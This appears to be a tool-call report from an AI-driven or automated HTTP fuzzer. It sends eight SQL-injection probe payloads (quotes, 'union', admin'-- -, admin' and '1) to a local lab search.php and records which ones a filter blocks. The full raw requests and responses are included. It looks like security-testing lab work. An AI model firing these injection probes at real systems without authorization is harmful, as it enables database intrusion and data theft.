# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsGZsmE9jS6DzHmZvvIxAjD0fF
- **Identifier**: search_waf_locate2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
form:
    username: '{{params(p)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 8
method: POST
query: {}
redirect-times: 3
runtime_id: bc64f571-ca6c-47a2-9742-963918c6c74e
timeout: 10
url: http://127.0.0.1:8080/search.php
variables:
    p:
        - ''''
        - or
        - OR
        - union
        - admin'-- -
        - admin'#
        - admin
        - admin' and '1
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 12\r\n\r\nusername=%27",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 261,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3163905079.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 11\r\n\r\nusername=or",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 260,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1464448329.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 17,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 11\r\n\r\nusername=OR",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 260,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3785553094.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 14\r\n\r\nusername=union",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 263,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2363689752.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 77,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 21\r\n\r\nusername=admin%27--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 270,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 77\r\n\r\nYou are connected successfully!\u003cbr/\u003e \u003cstrong\u003esome item is filtered! \u003c/strong\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1256587197.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 77\r\n\r\nYou are connected successfully!\u003cbr/\u003e \u003cstrong\u003esome item is filtered! \u003c/strong\u003e",
      "response_received": true,
      "response_size": 274,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 20\r\n\r\nusername=admin%27%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4018785260.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 385,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 14\r\n\r\nusername=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 263,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 385\r\n\r\nYou are connected successfully!\u003cbr/\u003e User exists: admin\u003cbr/\u003e\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-92893325.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 385\r\n\r\nYou are connected successfully!\u003cbr/\u003e User exists: admin\u003cbr/\u003e\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 583,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 77,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 26\r\n\r\nusername=admin%27+and+%271",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 275,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 77\r\n\r\nYou are connected successfully!\u003cbr/\u003e \u003cstrong\u003esome item is filtered! \u003c/strong\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1230283113.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:32:03 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 77\r\n\r\nYou are connected successfully!\u003cbr/\u003e \u003cstrong\u003esome item is filtered! \u003c/strong\u003e",
      "response_received": true,
      "response_size": 274,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4173380800.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=3 ===
[info] [1/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=12ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:8080/search.php -> status=200, body=77 bytes, duration=10ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:8080/search.php -> status=200, body=385 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/8] http://127.0.0.1:8080/search.php -> status=200, body=77 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4173380800.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 7ms
request #1 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

username=%27
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3163905079.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #2 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 12ms
request #2 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

username=or
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1464448329.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #3 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 17ms
request #3 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

username=OR
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3785553094.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #4 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 11ms
request #4 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

username=union
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2363689752.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #5 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 77 bytes
Duration: 10ms
request #5 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 21

username=admin%27--+-
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1256587197.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>

--- Request #6 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 11ms
request #6 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

username=admin%27%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4018785260.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #7 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 385 bytes
Duration: 7ms
request #7 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

username=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-92893325.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
